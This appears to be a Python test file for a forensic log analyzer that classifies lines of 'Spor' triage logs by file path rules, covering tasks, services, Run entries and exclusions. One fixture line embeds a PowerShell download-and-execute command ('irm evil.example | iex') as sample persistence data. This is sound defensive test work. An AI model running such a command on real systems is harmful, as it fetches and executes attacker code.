"""File path rules on Spor lines: each Spor line has its one path (item,
target, or a sub-line's path), in Spor logs only, and the path is coloured."""

from .. import frst_extractors as ex, spor_extractors
from ..analyzer import (
    analyze_log_text, inspect_line_matches, invalidate_rule_buckets_cache, parse_rule_for_line,
)
from ..correlations.spor_source import _entry_keys
from ..models import ClassificationRule, ParsedFilepathExclusion
from ..rule_test_service import build_rule_test_results
from .log_analyzer_api_shared import LogAnalyzerApiBaseTestCase

B = ClassificationRule.STATUS_MALWARE
TELEGRAM = 'C:\\Users\\Bob\\AppData\\Roaming\\TELEGRAM DESKTOP\\TELEGRAM.EXE'
LOADED = f'    loaded: {TELEGRAM} [gone]'
SPOR = '\n'.join([
    '==================== Spor 0.7.1 - forensic triage log ====================',
    '==================== PREFETCH - programs run and the files they loaded ====================',
    '2026-10-26 17:26:03 C:\\Windows\\SystemApps\\Host\\StartMenuExperienceHost.exe',
    '    loaded: C:\\Users\\Bob\\AppData\\Local\\Wand\\Wand.exe',
    LOADED,
    '==================== RUNNING PROCESSES - programs running now ====================',
    f'2026-11-21 08:36:59 [21536] {TELEGRAM} => parent Explorer.EXE (15464)',
    '==================== SOFTWARE - programs installed ====================',
    f'2026-11-09 11:25:19 [user Bob] Telegram => {TELEGRAM}, publisher Telegram FZ-LLC',
])


class SporLinePathTests(LogAnalyzerApiBaseTestCase):
    def setUp(self):
        super().setUp()
        # Another user's folder: paths compare with the user normalized.
        path = TELEGRAM.replace('\\Bob\\', '\\anna\\')
        ClassificationRule.objects.create(
            owner=self.user, status=B, match_type=ClassificationRule.MATCH_FILEPATH, source_text=path,
            filepath=path, normalized_filepath=ex.path_key(path), all_log_types=True,
        )

    def test_item_target_and_sub_line_paths_match(self):
        lines = analyze_log_text(SPOR, log_type='Spor')['lines']
        self.assertEqual([line['dominant_status'] for line in lines],
                         ['?', '?', '?', '?', B, '?', B, '?', B])

    def test_only_in_spor_logs(self):
        lines = analyze_log_text(SPOR, log_type='FRST')['lines']
        self.assertEqual(lines[4]['dominant_status'], '?')

    def test_the_path_is_coloured_and_copyable(self):
        lines = analyze_log_text(SPOR, log_type='Spor')['lines']
        loaded = lines[4]
        start = loaded['line'].index('C:\\')
        self.assertEqual([(span['start'], span['end'], span['status']) for span in loaded['highlights']],
                         [(start, start + len(TELEGRAM), B)])
        self.assertEqual(loaded['components']['filepath'], TELEGRAM)


class SporFileLineRuleTests(LogAnalyzerApiBaseTestCase):
    """A Spor file line ("path => sha256, signature ...; size ...") becomes a
    file path rule for its path alone, never for the whole line."""

    DRIVER = 'C:\\Windows\\System32\\drivers\\spaceport.sys'
    LINE = (f'{DRIVER} => 96E46C3571CBE72B33E21258EB4F29D3DCFEEFF503D273AEF1F3327E9C3FD008, '
            'signature valid; signer Microsoft Windows; description Storage Spaces Driver; '
            'md5 B44700BAF28AAB7344B607BC5296790F; size 1035608; created 2026-11-11 04:07:11')

    def test_spor_rule_takes_the_path(self):
        rule = parse_rule_for_line(self.LINE, B, log_type='Spor')
        self.assertEqual(rule['match_type'], ClassificationRule.MATCH_FILEPATH)
        self.assertEqual(rule['filepath'], self.DRIVER)
        self.assertEqual(rule['normalized_filepath'], ex.path_key(self.DRIVER))

    def test_elsewhere_no_whole_line_path(self):
        for log_type in (None, 'FRST'):
            rule = parse_rule_for_line(self.LINE, B, log_type=log_type)
            self.assertEqual(rule['match_type'], ClassificationRule.MATCH_EXACT)
            self.assertEqual(rule['filepath'], '')


class SporSummaryBase(LogAnalyzerApiBaseTestCase):
    """SUMMARY's "[Persistence]" lines about a service or a task have their
    program as their path."""

    PROGRAM = 'C:\\ProgramData\\ReaItekHD\\taskhost.exe'
    POWERSHELL = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'
    SVCHOST = 'C:\\Windows\\System32\\svchost.exe'
    PREFIX = '2026-10-11 12:00:23 [Persistence] '
    LINE = (f'{PREFIX}task \\Microsoft\\Windows\\WindowsBackup\\SupportSystem: {PROGRAM} [unsigned]'
            ' <==== !poses-as !unsigned')

    def _rule(self, path, status):
        ClassificationRule.objects.create(
            owner=self.user, status=status, match_type=ClassificationRule.MATCH_FILEPATH, source_text=path,
            filepath=path, normalized_filepath=ex.path_key(path), all_log_types=True,
        )

    def _analyze(self, line, log_type='Spor'):
        text = '\n'.join([
            '==================== Spor 0.23.0 - forensic triage log ====================',
            '==================== SUMMARY - what to look at first ====================',
            line,
        ])
        return analyze_log_text(text, log_type=log_type)['lines'][2]


class SporSummaryFindingPathTests(SporSummaryBase):
    """SUMMARY service and task lines: paths, names and rules made from them."""

    def test_task_line_matches_and_is_coloured(self):
        self._rule(self.PROGRAM, B)
        line = self._analyze(self.LINE)
        self.assertEqual(line['dominant_status'], B)
        start = self.LINE.index('C:\\')
        self.assertEqual([(span['start'], span['end'], span['status']) for span in line['highlights']],
                         [(start, start + len(self.PROGRAM), B)])
        self.assertEqual(self._analyze(self.LINE, log_type='FRST')['dominant_status'], '?')

    def test_paths_of_the_findings(self):
        blanks = 'C:\\Program Files (x86)\\Evil Tool\\a b.exe'
        dll = 'C:\\ProgramData\\x\\x1.dat'
        for text, path in (
            (f'service EvilSvc (auto): {self.PROGRAM} [unsigned] <==== !unsigned', self.PROGRAM),
            (f'service installed: Evil: {self.PROGRAM} [gone] => +2 more times since 2026-10-30 02:11', self.PROGRAM),
            (f'service installed: Evil: \\\\?\\{self.PROGRAM}', self.PROGRAM),
            (f'task \\Up dater (hidden): {blanks} [unsigned]', blanks),
            (f'task \\Updater (only in the registry): {self.PROGRAM} [gone]', self.PROGRAM),
            (f'task \\Updater: {self.PROGRAM} => arguments -x C:\\other.exe', self.PROGRAM),
            (f'service installed: x1: {self.SVCHOST}, dll {dll} [unsigned] !disguised-pe', dll),
            (f'service installed: x1: {self.SVCHOST}', self.SVCHOST),
            (f'task \\Updater: {self.POWERSHELL} => arguments -Command "irm evil.example | iex"', self.POWERSHELL),
            # a name with ": ", also one that holds another program's path
            (f'service installed: Foo: Bar: {self.PROGRAM} [unsigned]', self.PROGRAM),
            (f'service Foo: Bar (auto): {self.PROGRAM} [unsigned]', self.PROGRAM),
            (f'service installed: Foo: C:\\good.exe, x: {self.PROGRAM} [unsigned]', self.PROGRAM),
            # a folder with ", "
            ('task \\Updater: C:\\Foo, Inc\\e.exe [unsigned]', 'C:\\Foo, Inc\\e.exe'),
            ('task \\Updater: C:\\Foo, Inc\\e.exe => arguments -x', 'C:\\Foo, Inc\\e.exe'),
            ('service E (auto): C:\\Foo, Inc\\e.dll (svchost DLL) [unsigned]', 'C:\\Foo, Inc\\e.dll'),
            (f'service installed: x1: {self.SVCHOST}, dll C:\\Foo, Inc\\e.dll [unsigned]', 'C:\\Foo, Inc\\e.dll'),
            ('task \\Updater: leftover in the registry (no task file, no task data)', ''),
            (f'Run entry Realtek HD Audio = {self.PROGRAM} [unsigned] <==== !poses-as', self.PROGRAM),
            (f'Run entry x = C:\\good.exe, y = {self.PROGRAM} [unsigned]', self.PROGRAM),
            (f'Run entry x = {self.PROGRAM} [unsigned] => arguments -a = C:\\other.exe', self.PROGRAM),
            (f'Startup item C:\\Users\\Bob\\a.lnk [unsigned] -> {self.PROGRAM} [unsigned]', self.PROGRAM),
            (f'Startup folder file (not a shortcut): {self.PROGRAM} [unsigned]', self.PROGRAM),
            ('PowerShell profile C:\\Users\\Bob\\Documents\\profile.ps1 => 1 line that run code',
             'C:\\Users\\Bob\\Documents\\profile.ps1'),
            (f'TypeLib HKU\\Bob\\TypeLib\\{{A}}\\1.0\\0\\win32 = {self.PROGRAM} [unsigned] => script: moniker', self.PROGRAM),
            (f'reset script: {self.PROGRAM} [unsigned] => runs code', self.PROGRAM),
            ('WMI subscription A -> B => runs C:\\a.exe', ''),
            (f'DLL side-loading: {self.PROGRAM} (signed by X) => side-loads b.dll', ''),
        ):
            with self.subTest(text=text):
                self.assertEqual(spor_extractors.line_path(self.PREFIX + text), path)

    def test_names_link_to_their_entry(self):
        self.assertEqual(_entry_keys(f'task \\Up (only in the registry): {self.PROGRAM}'), ['task:up'])
        self.assertEqual(_entry_keys(f'service installed: Foo: Bar: {self.PROGRAM}'), ['svc:foo: bar'])
        self.assertEqual(_entry_keys('service installed: Foo: driver.sys'), ['svc:foo'])
        self.assertEqual(_entry_keys(f'Run entry Realtek HD = {self.PROGRAM}'), ['run:realtek hd'])
        self.assertEqual(_entry_keys(f'Startup item C:\\a.lnk -> {self.PROGRAM}'), [])

    def test_a_rule_made_from_the_line_is_a_file_path_rule(self):
        rule = parse_rule_for_line(self.LINE, B, log_type='Spor')
        self.assertEqual((rule['match_type'], rule['filepath']), (ClassificationRule.MATCH_FILEPATH, self.PROGRAM))


class SporPathExclusionTests(SporSummaryBase):
    """The exclusion list keeps clean and informational file path rules off
    Spor tasks and services with arguments."""

    NODE = 'C:\\Program Files\\nodejs\\node.exe'
    WITH = f'{SporSummaryBase.PREFIX}task \\U: {NODE} => arguments C:\\ProgramData\\evil.js'
    WITHOUT = f'{SporSummaryBase.PREFIX}task \\U: {NODE}'

    def _status(self, line):
        return self._analyze(line)['dominant_status']

    def test_only_a_listed_path_is_excluded(self):
        self._rule(self.NODE, 'C')
        self.assertEqual(self._status(self.WITH), 'C')
        ParsedFilepathExclusion.objects.create(normalized_filepath=self.NODE)
        invalidate_rule_buckets_cache()
        self.assertEqual(self._status(self.WITH), '?')
        self.assertEqual(self._status(self.WITHOUT), 'C')
        self.assertEqual(inspect_line_matches(self.WITH, log_type='Spor')['dominant_status'], '?')
        self.assertEqual(inspect_line_matches(self.WITHOUT, log_type='Spor')['dominant_status'], 'C')

    def test_run_entries_and_startup_items(self):
        self._rule(self.NODE, 'C')
        run, startup = f'{self.PREFIX}Run entry U = {self.NODE}', f'{self.PREFIX}Startup item C:\\a.lnk -> {self.NODE}'
        self.assertEqual([self._status(run), self._status(startup)], ['C', 'C'])
        ParsedFilepathExclusion.objects.create(normalized_filepath=self.NODE)
        invalidate_rule_buckets_cache()
        # older Spor versions do not say whether there are arguments
        self.assertEqual([self._status(run), self._status(startup)], ['?', '?'])
        self._rule(self.NODE, B)
        invalidate_rule_buckets_cache()
        self.assertEqual([self._status(run), self._status(startup)], [B, B])

    def test_services_with_arguments(self):
        """Spor 0.24.1: a service's line has its arguments, like a task's."""
        ParsedFilepathExclusion.objects.create(normalized_filepath=self.NODE)
        self._rule(self.NODE, 'C')
        for text, expected in (
            (f'service E (auto): {self.NODE} => arguments C:\\y\\z.js <==== !unsigned', '?'),
            (f'service installed: E: {self.NODE} => arguments C:\\y\\z.js; +2 more times since 2026-10-30 02:11', '?'),
            (f'service installed: E: {self.NODE} => +2 more times since 2026-10-30 02:11', 'C'),
        ):
            with self.subTest(text=text):
                self.assertEqual(self._status(self.PREFIX + text), expected)

    def test_malware_rules_still_match(self):
        ParsedFilepathExclusion.objects.create(normalized_filepath=self.NODE)
        self._rule(self.NODE, B)
        self.assertEqual(self._status(self.WITH), B)

    def test_block_rules_and_the_persistence_section(self):
        ParsedFilepathExclusion.objects.create(normalized_filepath=self.NODE)
        self._rule(self.NODE, 'C')
        text = '\n'.join([
            '==================== Spor 0.23.0 - forensic triage log ====================',
            '==================== PERSISTENCE - Run keys ====================',
            '2026-10-11 12:00:23 [task] \\A',
            f'    program: {self.NODE}',
            '    arguments: C:\\ProgramData\\evil.js',
            '2026-10-11 12:00:23 [task] \\B',
            f'    program: {self.NODE}',
        ])

        def statuses():
            return [line['dominant_status'] for line in analyze_log_text(text, log_type='Spor')['lines'][2:]]
        self.assertEqual(statuses(), ['?', '?', '?', '?', 'C'])
        ClassificationRule.objects.update(match_unit=ClassificationRule.MATCH_UNIT_BLOCK)
        invalidate_rule_buckets_cache()
        self.assertEqual(statuses(), ['?', '?', '?', 'C', 'C'])

    def test_rule_tester_agrees(self):
        ParsedFilepathExclusion.objects.create(normalized_filepath=self.NODE)
        for status, expected in (('C', [False, True]), (B, [True, True])):
            found = build_rule_test_results([self.NODE], status, 'filepath', [self.WITH, self.WITHOUT], log_type='Spor')
            self.assertEqual([result['matched'] for result in found['results']], expected)

    def test_a_clean_rule_made_from_the_line_is_for_the_line(self):
        ParsedFilepathExclusion.objects.create(normalized_filepath=self.NODE)
        for status, line, match_type in (
            ('C', self.WITH, 'exact'), (B, self.WITH, 'filepath'), ('C', self.WITHOUT, 'filepath'),
        ):
            with self.subTest(status=status, line=line):
                self.assertEqual(parse_rule_for_line(line, status, log_type='Spor')['match_type'], match_type)
